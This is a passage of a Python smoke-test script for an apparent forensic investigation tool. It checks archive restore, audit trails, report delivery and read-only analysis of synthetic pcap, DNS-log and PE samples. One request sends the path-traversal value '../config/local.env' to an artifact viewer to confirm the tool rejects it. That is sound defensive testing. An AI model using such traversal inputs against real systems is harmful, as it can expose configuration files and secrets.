                    "output_sha256"
                )
            )
            investigation_handoff_rewrite_counts = (
                investigation_handoff_restore.get("path_rewrite_counts", {})
            )
            investigation_handoff_restored_paths_rewritten = (
                investigation_handoff_restored_case_status == 200
                and int(
                    investigation_handoff_rewrite_counts.get("cases", 0) or 0
                )
                >= 1
                and int(
                    investigation_handoff_rewrite_counts.get("evidence", 0)
                    or 0
                )
                >= 1
                and int(
                    investigation_handoff_rewrite_counts.get("commands", 0)
                    or 0
                )
                >= 1
                and is_relative_to(
                    Path(
                        str(
                            investigation_handoff_restored_case.get(
                                "case_dir_abs"
                            )
                            or ""
                        )
                    ),
                    restore_home,
                )
                and is_relative_to(
                    investigation_handoff_restored_evidence_path,
                    restore_home,
                )
                and is_relative_to(
                    investigation_handoff_restored_stdout_path,
                    restore_home,
                )
                and is_relative_to(
                    investigation_handoff_restored_stderr_path,
                    restore_home,
                )
            )
            investigation_handoff_restored_audit_authority_valid = (
                investigation_handoff_restored_audit_status == 200
                and investigation_handoff_restore.get("audit", {}).get(
                    "action_type"
                )
                == "investigation.handoff.restored"
                and any(
                    item.get("action_type") == "case.archive.restored"
                    for item in investigation_handoff_restored_audits
                )
                and any(
                    item.get("action_type")
                    == "investigation.handoff.restored"
                    for item in investigation_handoff_restored_audits
                )
            )
            investigation_handoff_no_llm_or_command_execution = (
                investigation_handoff_no_llm_or_command_execution
                and investigation_handoff_restore.get(
                    "side_effects",
                    {},
                ).get("calls_llm")
                is False
                and investigation_handoff_restore.get(
                    "side_effects",
                    {},
                ).get("executes_commands")
                is False
            )
            remove_smoke_case(
                restore_home,
                args.case_id,
                owned_by_this_run=True,
            )
            investigation_handoff_restore_case_removed_before_archive = not (
                restore_home / "cases" / args.case_id
            ).exists()
            case_restore_status, _, case_restore_body = upload_zip_file(
                f"{restore_base_url}/api/case-archives/restore",
                case_archive_zip_probe,
            )
            restored_case_read_status, _, restored_case_read_body = request(
                "GET", f"{restore_base_url}/api/cases/{args.case_id}"
            )
            restored_evidence_read_status, _, restored_evidence_read_body = request(
                "GET", f"{restore_base_url}/api/cases/{args.case_id}/evidence"
            )
            restored_commands_read_status, _, restored_commands_read_body = request(
                "GET", f"{restore_base_url}/api/cases/{args.case_id}/commands"
            )
            restored_audit_read_status, _, restored_audit_read_body = request(
                "GET", f"{restore_base_url}/api/cases/{args.case_id}/audit"
            )
            restored_case_probe = json.loads(restored_case_read_body.decode("utf-8"))
            restored_evidence_probe = json.loads(
                restored_evidence_read_body.decode("utf-8")
            )
            restored_commands_probe = json.loads(
                restored_commands_read_body.decode("utf-8")
            )
            restored_audit_probe = json.loads(restored_audit_read_body.decode("utf-8"))
            restored_evidence_items_probe = restored_evidence_probe.get("evidence", [])
            restored_command_items_probe = restored_commands_probe.get("commands", [])
            case_restore_paths_recomputed = (
                is_relative_to(Path(restored_case_probe.get("case_dir_abs", "")), restore_home)
                and bool(restored_evidence_items_probe)
                and all(
                    is_relative_to(Path(item.get("stored_abs_path", "")), restore_home)
                    for item in restored_evidence_items_probe
                )
                and bool(restored_command_items_probe)
                and all(
                    item.get("traceusb_home_abs") == str(restore_home.resolve())
                    and is_relative_to(Path(item.get("stdout_abs_path", "")), restore_home)
                    and is_relative_to(Path(item.get("stderr_abs_path", "")), restore_home)
                    for item in restored_command_items_probe
                )
            )
            case_restore_evidence_chain_intact = bool(restored_evidence_items_probe) and all(
                len(str(item.get("sha256", ""))) == 64
                and Path(item.get("stored_abs_path", "")).is_file()
                for item in restored_evidence_items_probe
            )
            case_restore_command_outputs_readable = bool(
                restored_command_items_probe
            ) and all(
                Path(item.get("stdout_abs_path", "")).is_file()
                and Path(item.get("stderr_abs_path", "")).is_file()
                for item in restored_command_items_probe
            )
            case_restore_audit_present = any(
                item.get("action_type") == "case.archive.restored"
                for item in restored_audit_probe.get("audit_events", [])
            )
        finally:
            terminate_process(restore_process)
            if restore_home.exists():
                shutil.rmtree(restore_home, ignore_errors=True)
        investigation_review_pre_graph_status, _, investigation_review_pre_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        investigation_review_pre_tasks_status, _, investigation_review_pre_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        investigation_review_pre_commands_status, _, investigation_review_pre_commands_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/commands"
        )
        investigation_review_status, _, investigation_review_body = request(
            "POST",
            f"{BASE_URL}/api/cases/{args.case_id}/reports/review",
        )
        investigation_review_consumer_pre_audit_status, _, investigation_review_consumer_pre_audit_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/audit"
        )
        investigation_review_consumer_status, _, investigation_review_consumer_body = request(
            "GET",
            f"{BASE_URL}/api/cases/{args.case_id}/reports/review/consumer",
        )
        investigation_review_consumer_post_audit_status, _, investigation_review_consumer_post_audit_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/audit"
        )
        investigation_review_post_graph_status, _, investigation_review_post_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        investigation_review_post_tasks_status, _, investigation_review_post_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        investigation_review_post_commands_status, _, investigation_review_post_commands_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/commands"
        )
        command_id = args.command_id or f"CMD-PORTABLE-SMOKE-{int(time.time())}"
        command_status, _, command_body = request(
            "POST",
            f"{BASE_URL}/api/commands/run",
            {
                "case_id": args.case_id,
                "command_id": command_id,
                "shell_type": "cmd",
                "command_text": "echo TraceUSB portable smoke",
                "timeout_seconds": 30,
            },
        )
        artifact_log_import_probe = json.loads(log_import_body.decode("utf-8"))
        artifact_binary_path = home / "cases" / args.case_id / "reports" / "artifact-viewer-smoke.bin"
        artifact_binary_path.parent.mkdir(parents=True, exist_ok=True)
        artifact_binary_path.write_bytes(b"\x00\xff\x00TRACEUSB artifact viewer smoke")
        artifact_binary_rel_path = artifact_binary_path.relative_to(home).as_posix()
        artifact_pre_graph_status, _, artifact_pre_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        artifact_pre_tasks_status, _, artifact_pre_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        artifact_pre_audit_status, _, artifact_pre_audit_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/audit"
        )
        artifact_view_status, _, artifact_stdout_body = request(
            "GET",
            artifact_view_url(
                args.case_id,
                ref_type="command",
                ref=command_id,
                artifact="stdout",
            ),
        )
        artifact_stderr_status, _, artifact_stderr_body = request(
            "GET",
            artifact_view_url(
                args.case_id,
                ref_type="command",
                ref=command_id,
                artifact="stderr",
            ),
        )
        artifact_command_evidence_status, _, artifact_command_evidence_body = request(
            "GET",
            artifact_view_url(
                args.case_id,
                ref_type="command",
                ref=command_id,
                artifact="evidence",
            ),
        )
        artifact_evidence_status, _, artifact_evidence_body = request(
            "GET",
            artifact_view_url(
                args.case_id,
                ref_type="evidence",
                ref=artifact_log_import_probe["evidence_id"],
                artifact="raw",
            ),
        )
        artifact_bounded_first_status, _, artifact_bounded_first_body = request(
            "GET",
            artifact_view_url(
                args.case_id,
                ref_type="evidence",
                ref=artifact_log_import_probe["evidence_id"],
                artifact="raw",
                limit=5,
            ),
        )
        artifact_bounded_first_probe = json.loads(
            artifact_bounded_first_body.decode("utf-8")
        )
        artifact_bounded_second_status, _, artifact_bounded_second_body = request(
            "GET",
            artifact_view_url(
                args.case_id,
                ref_type="evidence",
                ref=artifact_log_import_probe["evidence_id"],
                artifact="raw",
                offset=int(artifact_bounded_first_probe.get("next_offset") or 0),
                limit=5,
            ),
        )
        artifact_binary_status, _, artifact_binary_body = request(
            "GET",
            artifact_view_url(
                args.case_id,
                ref_type="rel_path",
                ref=artifact_binary_rel_path,
                artifact="file",
            ),
        )
        artifact_traversal_status, _, artifact_traversal_body = request_allow_http_error(
            "GET",
            artifact_view_url(
                args.case_id,
                ref_type="rel_path",
                ref="../config/local.env",
                artifact="file",
            ),
        )
        artifact_post_graph_status, _, artifact_post_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        artifact_post_tasks_status, _, artifact_post_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        artifact_post_audit_status, _, artifact_post_audit_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/audit"
        )
        case_read_status, _, case_read_body = request("GET", f"{BASE_URL}/api/cases/{args.case_id}")
        case_status_status, _, case_status_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/status"
        )
        graph_read_status, _, graph_read_body = request("GET", f"{BASE_URL}/api/cases/{args.case_id}/graph")
        evidence_read_status, _, evidence_read_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/evidence"
        )
        tasks_read_status, _, tasks_read_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        commands_read_status, _, commands_read_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/commands"
        )
        audit_read_status, _, audit_read_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/audit"
        )

        # Final Report Delivery Trust v1: the list projection is Audit-first and
        # read-only; each verified artifact is downloaded through the same
        # endpoint that revalidates its bounded bytes and SHA256.  Keep the
        # pre/post projections and filesystem signatures so this smoke proves
        # the consumer did not append Audit/DB/files while reading.
        final_delivery_case_dir = home / "cases" / args.case_id
        final_delivery_case_db = final_delivery_case_dir / "case.db"
        final_delivery_audit_log = final_delivery_case_dir / "audit.log"
        final_delivery_pre_graph_body = graph_read_body
        final_delivery_pre_tasks_body = tasks_read_body
        final_delivery_pre_commands_body = commands_read_body
        final_delivery_pre_audit_body = audit_read_body
        final_delivery_pre_case_db_signature = file_signature(final_delivery_case_db)
        final_delivery_pre_audit_log_signature = file_signature(final_delivery_audit_log)
        final_delivery_status, _, final_delivery_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/reports/final-delivery"
        )
        final_delivery = json.loads(final_delivery_body.decode("utf-8"))
        final_delivery_artifacts = final_delivery.get("artifacts", [])
        final_delivery_verified_artifacts = [
            item
            for item in final_delivery_artifacts
            if isinstance(item, dict) and item.get("status") == "verified"
        ]
        final_delivery_downloads: dict[str, tuple[int, bytes]] = {}
        for final_delivery_artifact in final_delivery_verified_artifacts:
            final_delivery_report_id = str(
                final_delivery_artifact.get("report_id", "")
            )
            if not final_delivery_report_id:
                continue
            final_delivery_downloads[final_delivery_report_id] = request(
                "GET",
                f"{BASE_URL}/api/cases/{args.case_id}/reports/final-delivery/"
                f"{urllib.parse.quote(final_delivery_report_id, safe='')}/download",
            )[::2]
        final_delivery_invalid_download_status, _, final_delivery_invalid_download_body = (
            request_allow_http_error(
                "GET",
                f"{BASE_URL}/api/cases/{args.case_id}/reports/final-delivery/"
                "RPT-20260804T000000Z-deadbeef/download",
            )
        )
        final_delivery_post_graph_status, _, final_delivery_post_graph_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/graph"
        )
        final_delivery_post_tasks_status, _, final_delivery_post_tasks_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/tasks"
        )
        final_delivery_post_commands_status, _, final_delivery_post_commands_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/commands"
        )
        final_delivery_post_audit_status, _, final_delivery_post_audit_body = request(
            "GET", f"{BASE_URL}/api/cases/{args.case_id}/audit"
        )
        final_delivery_post_case_db_signature = file_signature(final_delivery_case_db)
        final_delivery_post_audit_log_signature = file_signature(final_delivery_audit_log)

        settings = json.loads(settings_body.decode("utf-8"))
        readiness_text = readiness_body.decode("utf-8", errors="ignore")
        readiness = json.loads(readiness_text) if readiness_status == 200 else {}
        if not isinstance(readiness, dict):
            readiness = {}
        scenario = json.loads(scenario_body.decode("utf-8"))
        scenario_detail = json.loads(scenario_detail_body.decode("utf-8"))
        scenario_verify = json.loads(scenario_verify_body.decode("utf-8"))
        trace003_scenario_detail = json.loads(
            trace003_scenario_detail_body.decode("utf-8")
        )
        trace003_verify = json.loads(trace003_verify_body.decode("utf-8"))
        human_field_detail = json.loads(human_field_detail_body.decode("utf-8"))
        human_field_verify = json.loads(
            human_field_verify_body.decode("utf-8")
        )
        active_case_settings = json.loads(active_case_body.decode("utf-8"))
        active_case_readback = json.loads(active_case_readback_body.decode("utf-8"))
        case_create_conflict = json.loads(
            case_create_conflict_body.decode("utf-8")
        )
        case_bootstrap_pending = json.loads(
            case_bootstrap_pending_body.decode("utf-8")
        )
        case_bootstrap_complete = json.loads(
            case_bootstrap_complete_body.decode("utf-8")
        )
        case_bootstrap_replay = json.loads(
            case_bootstrap_replay_body.decode("utf-8")
        )
        case_bootstrap_readback = json.loads(
            case_bootstrap_readback_body.decode("utf-8")
        )
        evidence_search = json.loads(evidence_search_body.decode("utf-8"))
        evidence_search_repeat = json.loads(
            evidence_search_repeat_body.decode("utf-8")
        )
        evidence_search_metadata = json.loads(
            evidence_search_metadata_body.decode("utf-8")
        )
        evidence_pack = json.loads(evidence_pack_body.decode("utf-8"))
        evidence_pack_repeat = json.loads(evidence_pack_repeat_body.decode("utf-8"))
        evidence_pack_secret = json.loads(evidence_pack_secret_body.decode("utf-8"))
        evidence_pack_pre_graph = json.loads(evidence_pack_pre_graph_body.decode("utf-8"))
        evidence_pack_pre_tasks = json.loads(evidence_pack_pre_tasks_body.decode("utf-8"))
        evidence_pack_pre_audit = json.loads(evidence_pack_pre_audit_body.decode("utf-8"))
        evidence_pack_post_graph = json.loads(evidence_pack_post_graph_body.decode("utf-8"))
        evidence_pack_post_tasks = json.loads(evidence_pack_post_tasks_body.decode("utf-8"))
        evidence_pack_post_audit = json.loads(evidence_pack_post_audit_body.decode("utf-8"))
        persistence_preview = json.loads(persistence_preview_body.decode("utf-8"))
        persistence_repeat = json.loads(persistence_repeat_body.decode("utf-8"))
        persistence_traceability = json.loads(
            persistence_traceability_body.decode("utf-8")
        )
        nat_trace = json.loads(nat_trace_body.decode("utf-8"))
        packaged_evidence_read = json.loads(evidence_read_body.decode("utf-8"))
        packaged_backend = home / "backend"
        if str(packaged_backend) not in sys.path:
            sys.path.insert(0, str(packaged_backend))
        from app.application.agent_runtime import (
            TRACEUSB_DOMAIN_MCP_TOOL_ORDER as PACKAGED_DOMAIN_TOOL_ORDER,
        )
        from app.core.paths import RuntimePaths as PackagedRuntimePaths
        from app.services.case_read import (
            list_audit_events as packaged_list_audit_events,
            list_commands as packaged_list_commands,
            list_evidence as packaged_list_evidence,
            list_tasks as packaged_list_tasks,
            read_graph as packaged_read_graph,
        )
        from app.services.investigation_tools import (
            InvestigationToolRegistry as PackagedInvestigationToolRegistry,
        )
        from app.services.log_import import (
            import_evidence_path as packaged_import_evidence_path,
        )

        packaged_runtime = PackagedRuntimePaths.from_home(home)
        packaged_registry = PackagedInvestigationToolRegistry(
            packaged_runtime
        )
        packaged_manifest_names = [
            item.name for item in packaged_registry.manifest()
        ]
        runtime_tool_boundary_exact_42 = (
            packaged_manifest_names == list(PACKAGED_DOMAIN_TOOL_ORDER)
            and len(packaged_manifest_names) == 42
            and len(set(packaged_manifest_names)) == 42
            and "registry_hive_analyze" in packaged_manifest_names
            and "yara_x_scan" in packaged_manifest_names
            and "pcap_analyze" in packaged_manifest_names
            and "pcap_protocol_analyze" in packaged_manifest_names
            and "safe_archive_inventory" in packaged_manifest_names
            and "windows_host_collect" in packaged_manifest_names
            and "windows_persistence_collect" in packaged_manifest_names
            and "windows_authenticode_analyze" in packaged_manifest_names
            and "image_ocr_analyze" in packaged_manifest_names
        )
        packaged_nat_arguments = packaged_registry.validate(
            "nat_trace_analyze",
            "1.0.0",
            {
                "evidence_ids": nat_trace["matches"][0]["evidence_refs"],
                "foreign_ioc": "203.0.113.23",
                "public_egress_ip": "203.0.113.10",
                "router_interface": "10.10.0.1",
                "time_window_minutes": 5,
            },
        )
        packaged_nat_outcome = packaged_registry.execute(
            "nat_trace_analyze",
            "1.0.0",
            args.case_id,
            packaged_nat_arguments,
            runtime_tool_call_id="AGTC-PORTABLE-NAT-TRACE",
        )
        packaged_nat_details_json = json.dumps(
            packaged_nat_outcome.details,
            ensure_ascii=False,
            sort_keys=True,
        )
        runtime_nat_trace_analyze_status = packaged_nat_outcome.status.value
        runtime_nat_trace_analyze_match_count = packaged_nat_outcome.details.get(
            "match_count",
            0,
        )
        runtime_nat_trace_analyze_has_expected_host = any(
            item.get("downstream_host_ip") == "192.168.50.23"
            for item in packaged_nat_outcome.details.get("matches", [])
            if isinstance(item, dict)
        )
        runtime_nat_trace_analyze_no_raw_rows = (
            "raw_rows" not in packaged_nat_details_json
        )
        runtime_nat_trace_analyze_read_only = not any(
            packaged_nat_outcome.side_effects.model_dump().values()
        )
        packaged_triage_evidence_ids = [
            item["evidence_id"]
            for item in packaged_evidence_read.get("evidence", [])
            if item.get("source_type")
            in {"windows_netstat", "windows_process", "windows_processes"}
        ]
        packaged_triage_arguments = packaged_registry.validate(
            "triage_correlation_analyze",
            "1.0.0",
            {
                "evidence_ids": packaged_triage_evidence_ids,
                "ioc_ipv4s": ["203.0.113.23"],
            },
        )
        packaged_triage_outcome = packaged_registry.execute(
            "triage_correlation_analyze",
            "1.0.0",
            args.case_id,
            packaged_triage_arguments,
            runtime_tool_call_id="AGTC-PORTABLE-TRIAGE-CORRELATION",
        )
        packaged_triage_details_json = json.dumps(
            packaged_triage_outcome.details,
            ensure_ascii=False,
            sort_keys=True,
        )
        runtime_triage_correlation_analyze_status = (
            packaged_triage_outcome.status.value
        )
        runtime_triage_correlation_analyze_match_count = (
            packaged_triage_outcome.details.get("match_count", 0)
        )
        runtime_triage_correlation_analyze_has_expected_process = any(
            item.get("host_ip") == "192.168.50.23"
            and item.get("remote_ip") == "203.0.113.23"
            and item.get("process_id") == "4104"
            for item in packaged_triage_outcome.details.get("matches", [])
            if isinstance(item, dict)
        )
        runtime_triage_correlation_analyze_no_raw_rows = (
            "raw_rows" not in packaged_triage_details_json
            and "graph_node_ids" not in packaged_triage_details_json
            and "graph_edge_ids" not in packaged_triage_details_json
        )
        runtime_triage_correlation_analyze_read_only = not any(
            packaged_triage_outcome.side_effects.model_dump().values()
        )
        pcap_source = (
            home
            / "cases"
            / args.case_id
            / "imports"
            / "portable-pcap-smoke.pcap"
        )
        pcap_source.parent.mkdir(parents=True, exist_ok=True)
        pcap_ethernet = (
            b"\x00\x11\x22\x33\x44\x55"
            + b"\x66\x77\x88\x99\xaa\xbb"
            + b"\x08\x00"
        )
        pcap_ipv4 = struct.pack(
            "!BBHHHBBH4s4s",
            0x45,
            0,
            40,
            1,
            0,
            64,
            6,
            0,
            bytes([192, 0, 2, 10]),
            bytes([203, 0, 113, 23]),
        )
        pcap_packet = (
            pcap_ethernet
            + pcap_ipv4
            + struct.pack("!HH", 21831, 443)
            + b"\x00" * 16
        )
        pcap_source.write_bytes(
            b"\xd4\xc3\xb2\xa1"
            + struct.pack("<HHIIII", 2, 4, 0, 0, 65535, 1)
            + struct.pack(
                "<IIII",
                1_700_000_000,
                123456,
                len(pcap_packet),
                len(pcap_packet),
            )
            + pcap_packet
        )
        packaged_pcap_evidence = packaged_import_evidence_path(
            packaged_runtime,
            args.case_id,
            pcap_source,
            "packet_capture",
        )
        packaged_pcap_arguments = packaged_registry.validate(
            "pcap_analyze",
            "1.0.0",
            {
                "evidence_ids": [packaged_pcap_evidence.evidence_id],
                "filters": [
                    {
                        "filter_id": "target",
                        "ip_address": "203.0.113.23",
                        "ip_direction": "destination",
                        "dst_port": 443,
                        "protocol": "tcp",
                    },
                    {
                        "filter_id": "coverage-no-hit",
                        "ip_network": "198.51.100.0/24",
                    },
                ],
            },
        )
        packaged_pcap_outcome = packaged_registry.execute(
            "pcap_analyze",
            "1.0.0",
            args.case_id,
            packaged_pcap_arguments,
            runtime_tool_call_id="AGTC-PORTABLE-PCAP-ANALYZE",
        )
        packaged_pcap_details_json = json.dumps(
            packaged_pcap_outcome.details,
            ensure_ascii=False,
            sort_keys=True,
        )
        runtime_pcap_analyze_status = packaged_pcap_outcome.status.value
        runtime_pcap_analyze_match_count = packaged_pcap_outcome.details.get(
            "match_count",
            0,
        )
        runtime_pcap_analyze_expected_hit = (
            packaged_pcap_outcome.details.get("filter_results", [{}])[0].get(
                "match_count"
            )
            == 1
        )
        runtime_pcap_analyze_coverage_no_hit = (
            packaged_pcap_outcome.details.get("filter_results", [{}, {}])[1].get(
                "match_count"
            )
            == 0
            and packaged_pcap_outcome.details.get(
                "no_match_is_not_historical_absence"
            )
            is True
        )
        runtime_pcap_analyze_no_raw_payload = (
            "raw_packet" not in packaged_pcap_details_json
            and '"payload":' not in packaged_pcap_details_json
        )
        runtime_pcap_analyze_read_only = not any(
            packaged_pcap_outcome.side_effects.model_dump().values()
        )
        packaged_pcap_protocol_arguments = packaged_registry.validate(
            "pcap_protocol_analyze",
            "1.0.0",
            {
                "evidence_id": packaged_pcap_evidence.evidence_id,
                "packet_start": 1,
                "ip_hints": ["203.0.113.23"],
                "domain_hints": ["absent.example.test"],
                "port_hints": [443],
            },
        )
        packaged_pcap_protocol_outcome = packaged_registry.execute(
            "pcap_protocol_analyze",
            "1.0.0",
            args.case_id,
            packaged_pcap_protocol_arguments,
            runtime_tool_call_id="AGTC-PORTABLE-PCAP-PROTOCOL-MISSING",
        )
        packaged_pcap_protocol_details = packaged_pcap_protocol_outcome.details
        packaged_pcap_protocol_details_json = json.dumps(
            packaged_pcap_protocol_details,
            ensure_ascii=False,
            sort_keys=True,
        )
        runtime_pcap_protocol_analyze_status = (
            packaged_pcap_protocol_outcome.status.value
        )
        runtime_pcap_protocol_pack_missing_blocked = (
            runtime_pcap_protocol_analyze_status == "blocked"
            and packaged_pcap_protocol_outcome.error_code
            == "tool_pack_unavailable"
            and packaged_pcap_protocol_details.get("error_code")
            == "tool_pack_unavailable"
            and packaged_pcap_protocol_details.get("content_type")
            == "pcap_protocol_analysis_rejected"
        )
        runtime_pcap_protocol_missing_not_zero_hit = (
            packaged_pcap_protocol_details.get("partial_results_returned") is False
            and packaged_pcap_protocol_details.get("captured_stdout_bytes") == 0
            and packaged_pcap_protocol_details.get("captured_stderr_bytes") == 0
            and "coverage" not in packaged_pcap_protocol_details
            and "dns_observations" not in packaged_pcap_protocol_details
            and "tls_observations" not in packaged_pcap_protocol_details
            and "http_observations" not in packaged_pcap_protocol_details
            and "flow_summary" not in packaged_pcap_protocol_details
            and "hint_matches" not in packaged_pcap_protocol_details
        )
        runtime_pcap_protocol_missing_advisory_no_fact = (
            packaged_pcap_protocol_details.get("advisory_only") is True
            and packaged_pcap_protocol_details.get("confirmed_fact") is False
            and packaged_pcap_protocol_details.get("malware_confirmed") is False
            and packaged_pcap_protocol_details.get("incident_attribution") is False
        )
        runtime_pcap_protocol_missing_no_raw = (
            str(pcap_source) not in packaged_pcap_protocol_details_json
            and str(home) not in packaged_pcap_protocol_details_json
            and "stored_abs_path" not in packaged_pcap_protocol_details_json
            and "source_abs_path" not in packaged_pcap_protocol_details_json
            and '"raw_packet":' not in packaged_pcap_protocol_details_json
            and '"raw_stream":' not in packaged_pcap_protocol_details_json
            and '"payload":' not in packaged_pcap_protocol_details_json
            and packaged_pcap_protocol_details.get("raw_stderr_returned") is False
            and packaged_pcap_protocol_details.get("raw_packet_returned") is False
            and packaged_pcap_protocol_details.get("raw_stream_returned") is False
        )
        packaged_pcap_protocol_effects = (
            packaged_pcap_protocol_outcome.side_effects.model_dump()
        )
        runtime_pcap_protocol_missing_side_effect_contract = (
            packaged_pcap_protocol_effects.get("executes_command") is True
            and packaged_pcap_protocol_effects.get("writes_case_db") is False
            and packaged_pcap_protocol_effects.get("writes_files") is False
            and packaged_pcap_protocol_effects.get("writes_audit") is False
            and packaged_pcap_protocol_effects.get("calls_llm") is False
            and packaged_pcap_protocol_outcome.artifact_refs == []
            and packaged_pcap_protocol_outcome.audit_refs == []
        )
        dns_log_source = (
            home
            / "cases"
            / args.case_id
            / "imports"
            / "portable-dns-log-smoke.csv"
        )
        dns_log_payload = "\n".join(
            [
                (
                    "timestamp,client_ip,server_ip,query_name,query_type,"
                    "response_code,answers,unknown"
                ),
                (
                    "2026-07-28T07:08:09Z,192.0.2.10,192.0.2.53,"
                    "update.example.test,A,NOERROR,203.0.113.23,"
                    "TRACEUSB_PORTABLE_DNS_RAW_MARKER"
                ),
                (
                    "2026-07-28T07:08:10Z,192.0.2.10,192.0.2.53,"
                    "missing.example.test,A,NXDOMAIN,,ignored"
                ),
                (
                    "2026-07-28T07:08:11Z,192.0.2.11,192.0.2.53,"
                    "alias.example.test,CNAME,NOERROR,edge.example.test,ignored"
                ),
            ]
        ) + "\n"
        dns_log_source.write_text(
            dns_log_payload,
            encoding="utf-8",
            newline="\n",
        )
        packaged_dns_log_evidence = packaged_import_evidence_path(
            packaged_runtime,
            args.case_id,
            dns_log_source,
            "dns_log",
        )
        packaged_dns_log_arguments = packaged_registry.validate(
            "dns_log_analyze",
            "1.0.0",
            {
                "evidence_ids": [packaged_dns_log_evidence.evidence_id],
                "query_hints": [
                    {
                        "hint_id": "domain-hit",
                        "kind": "domain",
                        "value": "update.example.test",
                    },
                    {
                        "hint_id": "ipv4-hit",
                        "kind": "ipv4",
                        "value": "203.0.113.23",
                    },
                    {
                        "hint_id": "zero-hit",
                        "kind": "domain",
                        "value": "absent.example.test",
                    },
                ],
            },
        )
        packaged_dns_log_outcome = packaged_registry.execute(
            "dns_log_analyze",
            "1.0.0",
            args.case_id,
            packaged_dns_log_arguments,
            runtime_tool_call_id="AGTC-PORTABLE-DNS-LOG-ANALYZE",
        )
        packaged_dns_log_details_json = json.dumps(
            packaged_dns_log_outcome.details,
            ensure_ascii=False,
            sort_keys=True,
        )
        runtime_dns_log_analyze_status = (
            packaged_dns_log_outcome.status.value
        )
        runtime_dns_log_analyze_parsed_count = (
            packaged_dns_log_outcome.details.get("summary", {}).get(
                "parsed_query_count"
            )
        )
        packaged_dns_hint_results = {
            str(item.get("hint_id") or ""): item
            for item in packaged_dns_log_outcome.details.get(
                "hint_results",
                [],
            )
            if isinstance(item, dict)
        }
        runtime_dns_log_analyze_hint_matches = (
            packaged_dns_hint_results.get("domain-hit", {}).get("match_count")
            == 1
            and packaged_dns_hint_results.get("ipv4-hit", {}).get("match_count")
            == 1
            and packaged_dns_hint_results.get("zero-hit", {}).get("match_count")
            == 0
            and packaged_dns_hint_results.get("zero-hit", {}).get(
                "no_match_is_not_historical_absence"
            )
            is True
        )
        runtime_dns_log_analyze_nxdomain = (
            packaged_dns_log_outcome.details.get("summary", {}).get(
                "nxdomain_count"
            )
            == 1
        )
        packaged_dns_coverage = packaged_dns_log_outcome.details.get(
            "coverage",
            [{}],
        )[0]
        runtime_dns_log_analyze_coverage_complete = (
            packaged_dns_coverage.get("detected_format") == "csv"
            and packaged_dns_coverage.get("byte_size")
            == len(dns_log_payload.encode("utf-8"))
            and packaged_dns_coverage.get("bytes_read")
            == len(dns_log_payload.encode("utf-8"))
            and packaged_dns_coverage.get("byte_truncated") is False
            and packaged_dns_coverage.get("line_truncated") is False
            and packaged_dns_coverage.get("parsed_record_count") == 3
            and packaged_dns_coverage.get("scan_complete") is True
        )
        runtime_dns_log_analyze_no_raw = (
            packaged_dns_log_outcome.details.get("raw_lines_not_returned")
            is True
            and "TRACEUSB_PORTABLE_DNS_RAW_MARKER"
            not in packaged_dns_log_details_json
            and str(dns_log_source) not in packaged_dns_log_details_json
            and '"unknown":' not in packaged_dns_log_details_json
        )
        runtime_dns_log_analyze_no_verdict = (
            packaged_dns_log_outcome.details.get("external_lookup_performed")
            is False
            and packaged_dns_log_outcome.details.get("confirmed_fact") is False
            and packaged_dns_log_outcome.details.get("malware_confirmed") is False
            and packaged_dns_log_outcome.details.get("incident_attribution")
            is False
        )
        runtime_dns_log_analyze_read_only = not any(
            packaged_dns_log_outcome.side_effects.model_dump().values()
        )
        file_sample_source = (
            home
            / "cases"
            / args.case_id
            / "imports"
            / "portable-file-sample-smoke.exe"
        )
        file_sample_payload = build_synthetic_file_sample()
        file_sample_source.write_bytes(file_sample_payload)
        packaged_file_sample_evidence = packaged_import_evidence_path(
            packaged_runtime,
            args.case_id,
            file_sample_source,
            "file_sample",
        )
        packaged_file_sample_arguments = packaged_registry.validate(
            "file_sample_analyze",
            "1.0.0",
            {"evidence_id": packaged_file_sample_evidence.evidence_id},
        )
        packaged_file_sample_outcome = packaged_registry.execute(
            "file_sample_analyze",
            "1.0.0",
            args.case_id,
            packaged_file_sample_arguments,
            runtime_tool_call_id="AGTC-PORTABLE-FILE-SAMPLE-ANALYZE",
        )
        packaged_file_sample_details_json = json.dumps(
            packaged_file_sample_outcome.details,
            ensure_ascii=False,
            sort_keys=True,
        )
        runtime_file_sample_analyze_status = (
            packaged_file_sample_outcome.status.value
        )
        runtime_file_sample_analyze_hash_valid = (
            packaged_file_sample_outcome.details.get("hashes", {}).get("sha256")
            == hashlib.sha256(file_sample_payload).hexdigest()
        )
        packaged_pe = packaged_file_sample_outcome.details.get("pe", {})
        runtime_file_sample_analyze_pe_valid = (
            packaged_file_sample_outcome.details.get("schema_version")
            == "traceusb.file_sample_analysis.v2"
            and packaged_file_sample_outcome.details.get("file_format") == "pe"
            and packaged_pe.get("parsed") is True
            and packaged_pe.get("format") == "pe32_plus"
            and packaged_pe.get("machine", {}).get("name") == "x64"
            and packaged_pe.get("sections", [{}])[0].get("name") == ".text"
        )
        packaged_imports = packaged_pe.get("imports", {})
        packaged_import_libraries = packaged_imports.get("libraries", [])
        packaged_import_library = (
            packaged_import_libraries[0]
